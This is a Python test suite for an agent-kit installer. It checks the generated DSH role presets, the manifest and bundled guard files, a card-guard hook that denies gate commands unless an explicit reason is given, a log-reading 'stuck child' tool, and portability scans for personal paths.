    def listed(home):
        d = load(home / "package.json") or {}
        return d.get("dsh", {}).get("bundle", {}).get("patch")

    def stuck_line(home):
        return (f'\n- A child that seems stuck: run `python3 -I -B "{Path(os.path.abspath(home / "stuck.py")).as_posix()}"` first; '
                "look into logs or processes only for the child it flags.\n")

    every = [f"./presets/{r}.patch.yml" for r in ROLE_NAMES]
    H = base / "bundle"
    rc, out = ir("--target", "dsh", home=H)
    rcc, outc = ir("--target", "dsh", "--check", home=H)
    check("s1 dsh: without --apply the plan lists five MISSING roles and the bundle manifest and writes nothing; --check exits 1",
          rc == 0 and states(out) == dict.fromkeys(ROLE_NAMES, "MISSING") and "BUNDLE MISSING" in out and rcc == 1 and not H.exists(), (rc, rcc, out, outc))
    rc, out = ir("--target", "dsh", "--apply", home=H)
    rcc, outc = ir("--target", "dsh", "--check", home=H)
    got = {r: preset(H, r) for r in ROLE_NAMES}
    bad = [r for r, c in got.items() if not c or entry_problem(c["plugins"]) or len(plugins(c)) != len(c["plugins"])]
    check("s2 dsh: --apply writes one preset patch per role that passes the preset loader rules, and a package.json listing exactly those five; --check exits 0",
          rc == 0 and rcc == 0 and states(outc) == dict.fromkeys(ROLE_NAMES, "SAME") and not bad and listed(H) == every, (rc, rcc, bad, listed(H), out, outc))
    if not bad:
        host = (kit / "roles/host-dsh.md").read_bytes()
        texts = {r: (kit / f"roles/{r}.md").read_bytes() for r in ROLE_NAMES}
        texts["conductor"] = texts["strategist"] + b"\n" + texts["conductor"]
        extra = {"conductor": stuck_line(H).encode("utf-8")}
        wrong = [r for r, c in got.items() if plugins(c)["persona"]["config"]["prefix"].encode("utf-8") != (texts[r] + b"\n" + host).replace(b"\r\n", b"\n") + extra.get(r, b"")
                 or plugins(c)["tool-fs-search"].get("config") != {"sampleOverCapGlobResults": False}]
        wrong += [k for k, rx in ROLE_BANNED if rx.search(host.decode("utf-8"))]
        check("s3 dsh: each persona is the role text plus the DSH host note (nothing of one owner in it; the conductor also gets the stuck line), and tool-fs-search carries the setting DSH requires", not wrong, wrong)
        tools = {r: agents(c) for r, c in got.items()}
        ids = {c["id"] for c in got.values()}
        check("s4 dsh: the conductor starts card_engineer, worker and helper on installed presets; the card engineer's helper reaches depth 2; "
              "worker and helper delegate nothing; no child model is set without a DSH_MODEL_* key",
              set(tools["conductor"]) == {"subagent", "card_engineer", "worker", "helper"} and set(tools["card-engineer"]) == {"helper"}
              and tools["card-engineer"]["helper"]["maxDepth"] == 2 and not tools["worker"] and not tools["helper"]
              and all(c["agentPreset"] in ids for t in tools.values() for n, c in t.items() if n != "subagent")
              and not any("agentOptions" in c for t in tools.values() for c in t.values()), tools)
    before = tree(H)
    rc, out = ir("--target", "dsh", "--apply", home=H)
    check("s5 dsh: a second --apply writes nothing", rc == 0 and tree(H) == before, (rc, out))
    mine = b"# my preset\n"
    (H / "presets/worker.patch.yml").write_bytes(mine)
    K = base / "newer kit"
    shutil.copytree(kit / "roles", K / "roles")
    shutil.copy2(kit / "install_roles.py", K / "install_roles.py")
    (K / "roles/helper.md").write_bytes((kit / "roles/helper.md").read_bytes() + b"\nOne more rule.\n")
    rc0, out0 = ir("--target", "dsh", home=H, k=K)
    rc, out = ir("--target", "dsh", "--apply", home=H, k=K)
    check("s6 dsh: an edited preset is CHANGED and keeps its bytes (exit 1); a newer kit text is OUTDATED and is replaced with a backup",
          states(out0).get("helper") == "OUTDATED" and states(out0).get("worker") == "CHANGED" and rc == 1 and states(out).get("helper") == "SAME"
          and (H / "presets/worker.patch.yml").read_bytes() == mine and "One more rule." in (H / "presets/helper.patch.yml").read_text(encoding="utf-8")
          and len(list((H / "presets").glob("helper.patch.yml.bak-*"))) == 1, (rc0, out0, rc, out))
    O = base / "one"
    rc, out = ir("--target", "dsh", "--role", "helper", "--apply", home=O)
    own = b'{"name": "mine"}\n'
    only = listed(O)
    (O / "package.json").write_bytes(own)
    rc2, out2 = ir("--target", "dsh", "--apply", home=O)
    check("s7 dsh: --role writes one preset and the manifest lists only it; a package.json of your own is never touched (exit 1)",
          rc == 0 and only == ["./presets/helper.patch.yml"] and rc2 == 1 and "BUNDLE CHANGED" in out2 and (O / "package.json").read_bytes() == own,
          (rc, only, rc2, out2))
    proj = base / "proj"
    (proj / "tools").mkdir(parents=True)
    kenv = proj / "tools/kit.env"
    kenv.write_text("DSH_MODEL_CARDS=prov-a/model-a\nDSH_MODEL_WORKER=prov-b/vendor/model-b\nEFFORT_DEFAULT=medium\nEFFORT_WORKER=auto\n",
                    encoding="utf-8", newline="")
    M, N = base / "models", base / "refused"
    rc, out = ir("--target", "dsh", "--apply", home=M, cwd=proj)
    c, e = preset(M, "conductor"), preset(M, "card-engineer")
    opts = {n: t.get("agentOptions") for n, t in (agents(c) if c else {}).items()}
    kenv.write_text("DSH_MODEL_WORKER=just-a-model\n", encoding="utf-8", newline="")
    rc2, out2 = ir("--target", "dsh", "--apply", home=N, cwd=proj)
    check("s8 dsh: DSH_MODEL_<tier>=<provider>/<model> and the EFFORT_* level go to the child tools; a value without a provider is refused and nothing written",
          rc == 0 and opts == {"subagent": None, "card_engineer": {"provider": "prov-a", "model": "model-a", "reasoningEffort": "medium"},
                               "worker": {"provider": "prov-b", "model": "vendor/model-b"}, "helper": None} and e is not None
          and rc2 == 2 and "DSH_MODEL_WORKER" in out2 and not N.exists(), (rc, opts, rc2, out2))
    rc, out = ir("--doctor")
    rca, outa = ir("--target", "dsh", "--apply")
    rc2, out2 = ir("--doctor")
    check("s9 dsh: where DSH is the only host, --doctor warns with the command, --apply without --home writes ~/.aw-kit/dsh-roles, --doctor then "
          "says OK without claiming DSH loaded it; the DSH folder is never written",
          rc == 0 and out.startswith("WARN dsh: missing ") and "--target dsh --apply" in out and rca == 0 and listed(user / ".aw-kit/dsh-roles") == every
          and rc2 == 0 and out2.startswith("OK dsh:") and "not checked" in out2 and sorted(tree(dshome)) == ["cordis.patch.yml"], (out, rca, outa, out2))

    # ---- S-274: the card engineer's guard comes with the bundle
    name, src = "aw-card-guard.mjs", (kit / "roles/aw-card-guard.mjs").read_bytes().replace(b"\r\n", b"\n")

    def guard_state(out):
        return re.findall(r"^GUARD (MISSING|SAME|OUTDATED|CHANGED)\b", out, re.M)

    G = base / "guard"
    rc0, out0 = ir("--target", "dsh", home=G)
    planned = G.exists()
    rc, out = ir("--target", "dsh", "--apply", home=G)
    manifest = load(G / "presets/.aw-roles.json") or {}
    check("gd1 dsh guard: the plan says GUARD MISSING and writes nothing; --apply writes the kit's guard into the bundle folder before the card "
          "engineer's preset and records it in the manifest",
          rc0 == 0 and guard_state(out0) == ["MISSING"] and not planned and rc == 0 and guard_state(out) == ["SAME"] and (G / name).read_bytes() == src
          and name in manifest and 0 <= out.find("\nGUARD ") < out.find("\nROLE card-engineer "), (rc0, out0, rc, out, manifest))
    rc, out = ir("--target", "dsh", "--apply", home="relative guard", cwd=G.parent)
    rows = {r: [p["name"] for p in (preset(base / "relative guard", r) or {}).get("plugins", []) if p["id"] == "aw-card-guard"] for r in ROLE_NAMES}
    want = Path(os.path.abspath(base / "relative guard" / name))
    check("gd2 dsh guard: exactly the card engineer's preset has the plugin row, and it names the installed file by its absolute path "
          "with forward slashes (also for a relative --home)",
          rc == 0 and rows == {r: [want.as_posix()] if r == "card-engineer" else [] for r in ROLE_NAMES} and want.is_file(), (rc, rows, out))
    (G / name).write_bytes(b"// mine\n")
    rc, out = ir("--target", "dsh", "--apply", home=G)
    rcc, _ = ir("--target", "dsh", "--check", home=G)
    kept = (G / name).read_bytes()
    (G / name).write_bytes(src)
    (K / "roles/helper.md").write_bytes((kit / "roles/helper.md").read_bytes())
    (K / "roles" / name).write_bytes(src + b"// newer\n")
    rc0, out0 = ir("--target", "dsh", home=G, k=K)
    rc2, out2 = ir("--target", "dsh", "--apply", home=G, k=K)
    baks = list(G.glob(name + ".bak-*"))
    check("gd3 dsh guard: an edited guard is CHANGED, keeps its bytes and --apply and --check exit 1; a newer kit guard is OUTDATED and is "
          "replaced with a backup",
          rc == 1 and rcc == 1 and guard_state(out) == ["CHANGED"] and kept == b"// mine\n" and guard_state(out0) == ["OUTDATED"] and rc2 == 0
          and (G / name).read_bytes() == src + b"// newer\n" and len(baks) == 1 and baks[0].read_bytes() == src, (rc, rcc, out, out0, rc2, out2))
    W, E = base / "guard worker", base / "guard cards"
    rc, out = ir("--target", "dsh", "--role", "worker", "--apply", home=W)
    rcc, outc = ir("--target", "dsh", "--role", "worker", "--check", home=W)
    rc2, out2 = ir("--target", "dsh", "--role", "card-engineer", "--apply", home=E)
    check("gd4 dsh guard: --role worker neither writes nor needs it; --role card-engineer writes it",
          rc == 0 and rcc == 0 and not (W / name).exists() and "GUARD " not in out + outc and rc2 == 0 and guard_state(out2) == ["SAME"]
          and (E / name).is_file(), (rc, out, rcc, outc, rc2, out2))
    B = user / ".aw-kit/dsh-roles"
    (B / name).unlink()
    rc, out = ir("--doctor")
    (B / name).write_bytes(src)
    rc2, out2 = ir("--doctor", k=K)
    check("gd5 dsh guard: --doctor says WARN, not OK, while the guard is missing or outdated",
          out.startswith("WARN dsh: missing card-guard") and out2.startswith("WARN dsh: ") and "outdated card-guard" in out2, (rc, out, rc2, out2))
    # ---- S-317: the delete guard and the copies come with the bundle, for every role
    vfiles = ("aw-delete-guard.mjs", "aw-vault-hook.mjs", "aw_vault.py")
    V = base / "vault mount"
    rc0, out0 = ir("--target", "dsh", home=V)
    planned = V.exists()
    rc, out = ir("--target", "dsh", "--apply", home=V)
    manifest = load(V / "presets/.aw-roles.json") or {}
    check("vm1 dsh copies: the plan says MISSING for the three files and writes nothing; --apply writes the kit's bytes and records them",
          rc0 == 0 and not planned and rc == 0 and all(re.search(rf"(?m)^{label} MISSING ", out0) and re.search(rf"(?m)^{label} SAME ", out)
          for label in ("DELETE-HOOK", "VAULT-HOOK", "VAULT-TOOL"))
          and all(n in manifest and (V / n).read_bytes() == (kit / "roles" / n).read_bytes().replace(b"\r\n", b"\n") for n in vfiles),
          (rc0, out0, rc, out, manifest))
    got = {r: [p for p in (preset(V, r) or {}).get("plugins", []) if p["id"] in ("aw-delete-guard", "aw-vault-hook")] for r in ROLE_NAMES}
    check("vm2 dsh copies: every preset mounts the delete guard and then the vault hook, by absolute path, the hook with its role",
          got == {r: [{"id": "aw-delete-guard", "name": Path(os.path.abspath(V / vfiles[0])).as_posix()},
                      {"id": "aw-vault-hook", "name": Path(os.path.abspath(V / vfiles[1])).as_posix(), "config": {"role": r}}]
                  for r in ROLE_NAMES}, got)
    before = tree(V)
    rc, out = ir("--target", "dsh", "--apply", home=V)
    check("vm3 dsh copies: a second --apply changes no byte and no time", rc == 0 and tree(V) == before, (rc, out))
    W = base / "vault worker"
    rc, out = ir("--target", "dsh", "--role", "worker", "--apply", home=W)
    check("vm4 dsh copies: --role worker writes the three files too", rc == 0 and all((W / n).is_file() for n in vfiles), (rc, out))
    vname = "vm5 dsh copies: node aw-delete-guard.mjs --self-test of the installed file ends with PASS"
    if not shutil.which("node"):
        skip(vname, "no node on PATH")
    else:
        rc, out = sh([shutil.which("node"), V / vfiles[0], "--self-test"], cwd=base)
        check(vname, rc == 0 and "DELETE-GUARD SELFTEST PASS" in out, (rc, out))
    # ---- S-275: stuck.py comes with the bundle, for the conductor
    tname, tsrc = "stuck.py", (kit / "roles/stuck.py").read_bytes().replace(b"\r\n", b"\n")

    def tool_state(out):
        return re.findall(r"^STUCK (MISSING|SAME|OUTDATED|CHANGED)\b", out, re.M)

    S = base / "stuck tool"
    rc0, out0 = ir("--target", "dsh", home=S)
    planned = S.exists()
    rc, out = ir("--target", "dsh", "--apply", home=S)
    manifest = load(S / "presets/.aw-roles.json") or {}
    check("st1 dsh stuck: the plan says STUCK MISSING and writes nothing; --apply writes the kit's stuck.py into the bundle folder before the "
          "conductor's preset and records it in the manifest",
          rc0 == 0 and tool_state(out0) == ["MISSING"] and not planned and rc == 0 and tool_state(out) == ["SAME"] and (S / tname).read_bytes() == tsrc
          and tname in manifest and 0 <= out.find("\nSTUCK ") < out.find("\nROLE conductor "), (rc0, out0, rc, out, manifest))
    rc, out = ir("--target", "dsh", "--apply", home="relative stuck", cwd=S.parent)
    heads = {r: plugins(preset(base / "relative stuck", r))["persona"]["config"]["prefix"] for r in ROLE_NAMES if preset(base / "relative stuck", r)}
    named = re.findall(r'python3 -I -B "([^"\n]+stuck\.py)"', heads.get("conductor", ""))
    rcr, outr = sh([sys.executable, "-I", "-B", named[0] if named else "no file named", "--self-test"], cwd=user)
    check("st2 dsh stuck: the line stands in the conductor's preset only and names the installed file by its absolute, quoted path with forward "
          "slashes (also for a relative --home); that file exists and runs",
          rc == 0 and len(heads) == 5 and [r for r, h in heads.items() if "stuck" in h] == ["conductor"]
          and heads["conductor"].endswith(stuck_line(base / "relative stuck")) and named == [Path(os.path.abspath(base / "relative stuck" / tname)).as_posix()]
          and rcr == 0 and "STUCK SELFTEST PASS" in outr, (rc, named, rcr, outr))
    (S / tname).write_bytes(b"# mine\n")
    rc, out = ir("--target", "dsh", "--apply", home=S)
    rcc, _ = ir("--target", "dsh", "--check", home=S)
    kept = (S / tname).read_bytes()
    (S / tname).write_bytes(tsrc)
    (K / "roles" / tname).write_bytes(tsrc + b"# newer\n")
    (K / "roles/aw-card-guard.mjs").write_bytes((kit / "roles/aw-card-guard.mjs").read_bytes())
    rc0, out0 = ir("--target", "dsh", home=S, k=K)
    rc2, out2 = ir("--target", "dsh", "--apply", home=S, k=K)
    baks = list(S.glob(tname + ".bak-*"))
    check("st3 dsh stuck: an edited stuck.py is CHANGED, keeps its bytes and --apply and --check exit 1; a newer kit file is OUTDATED and is "
          "replaced with a backup",
          rc == 1 and rcc == 1 and tool_state(out) == ["CHANGED"] and kept == b"# mine\n" and tool_state(out0) == ["OUTDATED"] and rc2 == 0
          and (S / tname).read_bytes() == tsrc + b"# newer\n" and len(baks) == 1 and baks[0].read_bytes() == tsrc, (rc, rcc, out, out0, rc2, out2))
    W, E, C = base / "stuck worker", base / "stuck cards", base / "stuck conductor"
    rc, out = ir("--target", "dsh", "--role", "worker", "--apply", home=W)
    rcc, outc = ir("--target", "dsh", "--role", "card-engineer", "--apply", home=E)
    rc2, out2 = ir("--target", "dsh", "--role", "conductor", "--apply", home=C)
    check("st4 dsh stuck: --role worker and --role card-engineer neither write nor need it; --role conductor writes it",
          rc == 0 and rcc == 0 and not (W / tname).exists() and not (E / tname).exists() and "STUCK " not in out + outc and rc2 == 0
          and tool_state(out2) == ["SAME"] and (C / tname).is_file(), (rc, out, rcc, outc, rc2, out2))
    B = user / ".aw-kit/dsh-roles"
    (B / tname).unlink()
    rc, out = ir("--doctor")
    (B / tname).write_bytes(tsrc)
    rc2, out2 = ir("--doctor", k=K)
    check("st5 dsh stuck: --doctor says WARN, not OK, while stuck.py is missing or outdated",
          out.startswith("WARN dsh: missing stuck-tool") and out2.startswith("WARN dsh: ") and "outdated stuck-tool" in out2, (rc, out, rc2, out2))

    names = ("gd6 dsh guard: node aw-card-guard.mjs --self-test ends with CARD-GUARD SELFTEST PASS and exit 0",
             "gd7 dsh guard: mounted on a fake ctx it denies each refused form in pwsh and bash, also with an empty escape, and passes an escape "
             "with a reason, another tool and a harmless command; an import runs no self-test")
    node = shutil.which("node")
    if not node:
        for n in names:
            skip(n, "no node on PATH")
        return
    rc, out = sh([node, kit / "roles" / name, "--self-test"], cwd=base)
    check(names[0], rc == 0 and out.strip().splitlines()[-1:] != [] and out.strip().splitlines()[-1].startswith("CARD-GUARD SELFTEST PASS"), (rc, out))
    deny = ["python3 -I -B tools/aw.py dry-run T-7", "python3 tools/aw.py card-lint cards/T-7.md --strict", "python3 tools/aw.py queue-check q.md",
            "cd x && bash tools/gate.sh T-7", "pnpm gate", "npm run gate", "yarn run gate", "bash tools/gate.sh active # aw-own:",
            "bash tools/gate.sh active\n# aw-own:   \necho done"]
    cases = [[t, c, "deny"] for t in ("pwsh", "bash") for c in deny]
    cases += [["pwsh", "bash tools/gate.sh active\n# aw-own: the helper may not read this", "next"], ["read", deny[0], "next"],
              ["pwsh", "git status --short", "next"], ["bash", "python3 tools/aw.py next-id T", "next"]]
    probe = base / "probe.mjs"
    probe.write_text(
        "import { pathToFileURL } from 'node:url';\n"
        "import { readFileSync } from 'node:fs';\n"
        "const plugin = await import(pathToFileURL(process.argv[2]).href);\n"
        "const hooks = {};\n"
        "plugin.apply({ on: (event, fn) => { hooks[event] = fn; } });\n"
        "const got = JSON.parse(readFileSync(process.argv[3], 'utf8')).map(([tool, command]) => {\n"
        "  const r = hooks['tools/pre-execute']({ name: tool, arguments: { command } }, () => 'next');\n"
        "  return r === 'next' ? 'next' : r.kind === 'deny' && r.reason.includes('aw-own') ? 'deny' : 'other';\n"
        "});\n"
        "console.log(JSON.stringify({ name: plugin.name, inject: plugin.inject, got }));\n", encoding="utf-8", newline="\n")
    (base / "cases.json").write_text(json.dumps(cases), encoding="utf-8")
    rc, out = sh([node, probe, G.parent / "relative guard" / name, base / "cases.json", "--self-test"], cwd=base)
    try:
        res = json.loads(out)
    except ValueError:
        res = {}
    check(names[1], rc == 0 and res.get("name") == "aw-card-guard" and res.get("inject") == ["tools"]
          and res.get("got") == [c[2] for c in cases], (rc, out))


def section_stuck(work: Path, kit: Path = KIT):
    """S-275: roles/stuck.py on made-up DSH logs: the right children, nothing written, and never calm about a log it could not read."""
    print("\n-- stuck.py (S-275: made-up DSH logs only)")
    tool = kit / "roles/stuck.py"
    base = work / "stuck"
    base.mkdir()
    zstd = shutil.which("zstd")
    now = int(time.time() * 1000)

    def run(home, *a, **env):
        return sh([sys.executable, "-I", "-B", tool, *a], cwd=base, env={"DSH_HOME": str(home), **env})

    def pack(text):
        return subprocess.run([zstd, "-q", "-c"], input=text.encode("utf-8"), capture_output=True, check=True).stdout

    def log(home, sid, data, name="session.v4.jsonl.zstd"):
        d = home / "sessions/proj" / sid
        d.mkdir(parents=True)
        (d / name).write_bytes(data)
        return d / name

    def child(label, started, last, done=False, origin="subagent", command=None):
        ago = lambda m: now - m * 60000
        ev = [{"type": "session", "origin": origin, "createdAt": ago(started), "agentPreset": "preset-" + label, "cwd": "C:/work/alpha", "time": ago(started)},
              {"type": "subagent/descriptor", "data": {"label": label}, "time": ago(started)},
              {"type": "turn/start", "time": ago(started)},
              {"type": "tool/call", "time": ago(last), "data": {"callId": "c1", "name": "pwsh", "arguments": json.dumps({"command": command or "run " + label})}}]
        if done:
            ev.append({"type": "turn/end", "time": ago(last)})
        return "".join(json.dumps(e) + "\n" for e in ev)

    def tree(d):
        return {p.relative_to(d).as_posix(): (p.read_bytes() if p.is_file() else None, p.stat().st_mtime_ns) for p in sorted(d.rglob("*"))}

    def calm(out):
        return "No working child" in out

    rc, out = sh([sys.executable, "-I", "-B", tool, "--self-test"], cwd=base)
    check("sk1 stuck: --self-test ends with STUCK SELFTEST PASS and exit 0", rc == 0 and (out.strip().splitlines() or [""])[-1].startswith("STUCK SELFTEST PASS"), (rc, out))

    N = base / "no zstd"
    log(N, "a", b"not read")
    rc, out = run(N, PATH="")
    check("sk2 stuck: without a zstd program it says UNREADABLE and zstd, exits 2 and never says that no child is working",
          rc == 2 and out.startswith("UNREADABLE") and "zstd" in out and not calm(out), (rc, out))

    E, user = base / "empty", base / "home only"
    (E / "sessions").mkdir(parents=True)
    rc, out = run(base / "nowhere")
    rc2, out2 = run(E)
    rc3, out3 = run("", HOME=str(user), USERPROFILE=str(user))
    rc4, out4 = run(E, "soon")
    check("sk3 stuck: no sessions folder or no log in it is UNREADABLE with exit 2, not calm; without DSH_HOME the .dsh of the home folder is read; a bad argument is usage, exit 2",
          (rc, rc2, rc3, rc4) == (2, 2, 2, 2) and all(o.startswith("UNREADABLE") and not calm(o) for o in (out, out2, out3))
          and str(user / ".dsh" / "sessions") in out3 and out4.startswith("usage:"), (rc, out, rc2, out2, rc3, out3, rc4, out4))

    names = ("sk4 stuck: a silent child, a working child and one over an hour are listed with the command each waits on; a finished child and the root session are not; a half-written last frame is tolerated",
             "sk5 stuck: the sessions folder has the same bytes and times after the runs",
             "sk6 stuck: a log with no events or only another log name is UNREADABLE, exit 2 and not calm; beside one readable log it is counted and the exit is 0",
             "sk7 stuck: a log older than the hours asked for is not listed (default 6) and is with more hours")
    if not zstd:
        for n in names:
            skip(n, "no zstd on PATH")
        skip("sk8 stuck: the CUT line", "no zstd on PATH")
        return
    H = base / "dsh"
    log(H, "a", pack(child("silent", 50, 30, command="sleep   999\nnow")))
    half = pack(json.dumps({"type": "tool/result", "data": {"message": {"toolCallId": "c1"}}, "time": now}) + "\n")
    log(H, "b", pack(child("busy", 10, 1) + '{"type": "turn/en') + half[:len(half) // 2])
    log(H, "c", pack(child("finished", 40, 30, done=True)))
    log(H, "d", pack(child("root", 40, 30, origin="user")))
    log(H, "e", pack(child("long", 70, 2)))
    before = tree(H)
    rc, out = run(H)
    blocks = {b.strip().split("\n")[0].split(" | ")[-1]: b for b in out.split("\n\n") if " | " in b}
    check(names[0], rc == 0 and sorted(x.strip() for x in blocks) == ["busy", "long", "silent"] and "alpha | preset-silent | silent" in out
          and "SILENT 30 min - probably stuck" in blocks.get("silent", "") and "waiting 30 min: pwsh  sleep 999 now" in blocks.get("silent", "")
          and "\n   working; started 10 min ago" in blocks.get("busy", "") and "run busy" in blocks.get("busy", "")
          and "working over an hour" in blocks.get("long", "") and not calm(out) and "UNREADABLE" not in out, (rc, out))
    run(H, "1000")
    check(names[1], tree(H) == before, sorted(tree(H)))
    U = base / "unreadable"
    log(U, "a", b"garbage, not zstd")
    log(U, "b", pack(child("old name", 5, 1)), name="session.v9.jsonl.zstd")
    rc, out = run(U)
    log(U, "c", pack(child("finished", 40, 30, done=True)))
    rc2, out2 = run(U)
    check(names[2], rc == 2 and out.count("UNREADABLE ") == 2 and "another name" in out and "2 log(s) could not be read" in out and not calm(out)
          and rc2 == 0 and out2.count("UNREADABLE ") == 2 and "No working child in the 1 log(s) read" in out2 and "2 log(s) could not be read" in out2, (rc, out, rc2, out2))
    O = base / "old"
    f = log(O, "a", pack(child("yesterday", 700, 600)))
    os.utime(f, (now / 1000 - 10 * 3600,) * 2)
    rc, out = run(O)
    rc2, out2 = run(O, "12")
    check(names[3], rc == 0 and "no session log was written in the last 6 h (1 older" in out and "yesterday" not in out
          and rc2 == 0 and "| yesterday" in out2, (rc, out, rc2, out2))

    C = base / "cut"
    cut = lambda label, kind: child(label, 40, 30) + json.dumps({"type": "turn/end", "time": now, "data": {"reason": {"kind": kind}}}) + "\n"
    log(C, "a", pack(cut("was cut", "max-tokens")))
    log(C, "b", pack(cut("went well", "completed")))
    rc, out = sh([sys.executable, "-I", "-B", tool], cwd=base, env={"DSH_HOME": str(C), "DSH_SESSION_ID": ""})
    check("sk8 stuck: a finished child whose last turn ended max-tokens gets one CUT line, a completed child gets none",
          rc == 0 and [x[:12] for x in out.splitlines() if x.startswith("CUT ")] == ["CUT was cut "], (rc, out))


# ---- S-236: the kit holds nothing of one owner; the kit folder comes from where the kit really is
# Personal paths and names, escaped or split so that this file does not match itself. `x` and `__foreign__` are the placeholder users of fixtures.
PERSONAL = re.compile("mint" r"s_v|mint" r"storms|(?<![\u0400-\u04ff])\u0418\u0432\u043e(?![\u0400-\u04ff])|\bIv[o]\b"
                      r"|Users(?:/|\\{1,2})(?!(?:x|__foreign__)\b)[A-Za-z0-9._-]+")
PERSONAL_ALLOWED = ("CHANGELOG.md",)   # release history; nothing else may name a real person or home folder
NEW_ENV_KEYS = ("PROFILE_CARDS", "PROFILE_WORKER", "PROFILE_HELPER", "PROFILE_CONDUCTOR", "DSH_MODEL_CARDS", "DSH_MODEL_WORKER", "DSH_MODEL_HELPER")


def section_portable(work: Path, kit: Path = KIT):
    hits = []
    for f in sorted(kit.rglob("*")):
        rel = f.relative_to(kit)
        if not f.is_file() or {".git", "__pycache__"} & set(rel.parts) or f.name == "desktop.ini" or rel.as_posix() in PERSONAL_ALLOWED:
            continue
        b = f.read_bytes()
        if b"\0" in b:
            continue
        hits += [f"{rel.as_posix()}:{n}" for n, ln in enumerate(b.decode("utf-8", errors="replace").splitlines(), 1) if PERSONAL.search(ln)]
    check("o1 no file of the kit holds a personal path or name (allowed list: CHANGELOG.md history; placeholder users x and __foreign__)", not hits, hits)

    env_txt = (kit / "payload/tools/kit.env").read_text(encoding="utf-8")
    check("o2 payload kit.env: KIT_HOME and the PROFILE_CARDS/WORKER/HELPER/CONDUCTOR and DSH_MODEL_CARDS/WORKER/HELPER keys are there and empty",
          all(re.search(rf"(?m)^{k}=$", env_txt) for k in ("KIT_HOME", *NEW_ENV_KEYS)), [ln for ln in env_txt.splitlines() if "=" in ln and ln[:1] != "#"])

    work.mkdir(parents=True, exist_ok=True)
    gcfg = work / "portable_gitconfig"
    gcfg.write_text("[user]\n\tname = Test\n\temail = t@e.invalid\n", encoding="utf-8", newline="\n")
    genv = {"GIT_CONFIG_GLOBAL": str(gcfg), "GIT_CONFIG_NOSYSTEM": "1"}
    kit2 = work / "moved kit"   # a copy at another place, with a space in the path
    shutil.copytree(kit, kit2, ignore=shutil.ignore_patterns(".git", "__pycache__", "desktop.ini"))
    proj = work / "portable_project"
    proj.mkdir()
    rc, out = sh([sys.executable, "-B", kit2 / "setup_project.py", proj, "portable"], cwd=proj, env=genv)
    ke = proj / "tools/kit.env"
    lines = ke.read_text(encoding="utf-8").splitlines() if ke.is_file() else []
    check("o3 setup_project.py writes KIT_HOME = the folder of the kit it runs from",
          f"KIT_HOME={kit2.resolve().as_posix()}" in lines, (rc, [ln for ln in lines if ln.startswith("KIT_HOME")], out[-200:]))

    def project(name, edit):
        d = work / name
        subprocess.run([sys.executable, "-I", "-B", str(kit / "init_project.py"), str(d), "--name", name], check=True, capture_output=True)
        f = d / "tools/kit.env"
        f.write_bytes(edit(f.read_bytes()))
        for args in (["init", "-q"], ["add", "-A"], ["commit", "-q", "-m", "init"]):
            sh(["git", "-C", d, *args], env=genv)
        rc_, out_ = sh([sys.executable, "-I", "-B", kit / "upgrade_project.py", d, "--apply"], env=genv)
        return f.read_bytes(), rc_, out_

    if (kit / ".git").exists():
        own = b"KIT_HOME=D:/my old kit\r\n"
        after, rc, out = project("portable_keep", lambda b: re.sub(rb"(?m)^KIT_HOME=.*\n", lambda m: own, b))
        check("o4 upgrade keeps an existing KIT_HOME line byte for byte", rc == 0 and after.count(own) == 1 and after.count(b"KIT_HOME=") == 1,
              (rc, [ln for ln in after.split(b"\n") if ln.startswith(b"KIT_HOME")], out[-200:]))
        after, rc, out = project("portable_add", lambda b: re.sub(rb"(?m)^(KIT_HOME|PROFILE_CARDS)=.*\n", b"", b))
        check("o5 upgrade adds a missing KIT_HOME with the kit's folder and a missing PROFILE_CARDS empty",
              rc == 0 and f"\nKIT_HOME={kit.resolve().as_posix()}\n".encode() in after.replace(b"\r\n", b"\n") and b"\nPROFILE_CARDS=\n" in after.replace(b"\r\n", b"\n"),
              (rc, after[-300:], out[-200:]))
    else:
        for cid in ("o4", "o5"):
            skip(f"{cid} upgrade keeps or adds KIT_HOME", NO_HISTORY)
    tpl = (kit / "payload/.hermes/plans/TASK_CARD.template.md").read_text(encoding="utf-8")
    rows = [(int(s), cmd) for s, cmd in re.findall(r"(?m)^\| \d+ \| .*?`timeout --signal=KILL (\d+) ([^`]+)`", tpl)]
    bad = [r for r in rows if r[0] > 590 or (r[0] < 300 and re.search(r"(gate|re_audit)\.sh", r[1]))]
    check("o9 the gate and re-audit rows of TASK_CARD.template.md pass card-lint L59 (at most 590 s, gate/re_audit at least 300 s)", len(rows) >= 5 and not bad, (len(rows), bad))
    if os.name != "nt":
        skip("o6 upgrade_kit.cmd with no kit folder known", "cmd.exe exists only on Windows")
        return
    (proj / "tools/kit.env").write_text("KIT_HOME=\n", encoding="utf-8", newline="\n")
    r = subprocess.run(["cmd", "/c", str(proj / "UPGRADE_KIT.cmd")], stdin=subprocess.DEVNULL, capture_output=True, text=True, encoding="utf-8",
                       errors="replace", env={k: v for k, v in os.environ.items() if k != "AW_KIT_HOME"}, timeout=60)
    check("o6 UPGRADE_KIT.cmd with an empty KIT_HOME and no AW_KIT_HOME says what to set and exits 1, with no owner path as a fallback",
          r.returncode == 1 and "set KIT_HOME" in r.stdout and "KIT-UPGRADE" not in r.stdout, (r.returncode, r.stdout[-300:], r.stderr[-200:]))


def section_shape(work):
    """Reply shape (2.9.0): critical questions and a skipped list; the one-question rule is gone from every prompt copy."""
    arch = (KIT / "payload/.hermes/prompts/ARCHITECT.md").read_text(encoding="utf-8")
    soul = (KIT / "profiles/hermes-architect.SOUL.md").read_text(encoding="utf-8")
    old = re.compile(r"ONE critical question|1-2 closing lines|last 1-2 lines")
    check("reply shape: payload ARCHITECT.md has the `Critical questions (usually 1-3, at most 5)` and `Skipped (no cap)` lines and no one-question rule",
          "Critical questions (usually 1-3, at most 5)" in arch and "Skipped (no cap)" in arch and not old.search(arch))
    check("reply shape: the thin architect SOUL names the critical questions (1-3, at most 5) and the skipped list and has no one-question rule",
          "critical questions (1-3, at most 5" in soul and "skipped list" in soul and not old.search(soul))
    left = [rel for p, rel in kit_files(KIT) if rel.startswith(("payload/", "profiles/")) and p.suffix in (".md", ".py", ".env", ".txt")
            and old.search(p.read_text(encoding="utf-8", errors="replace"))]
    check("reply shape: the old one-question rule is in no file of payload/ or profiles/", not left, left)
    tpl = (KIT / "payload/.hermes/plans/TASK_CARD.template.md").read_text(encoding="utf-8")  # S-43
    rows = [l for l in tpl.splitlines() if re.match(r"\| \d+ \| (?:RED: |GREEN: )?`", l)]
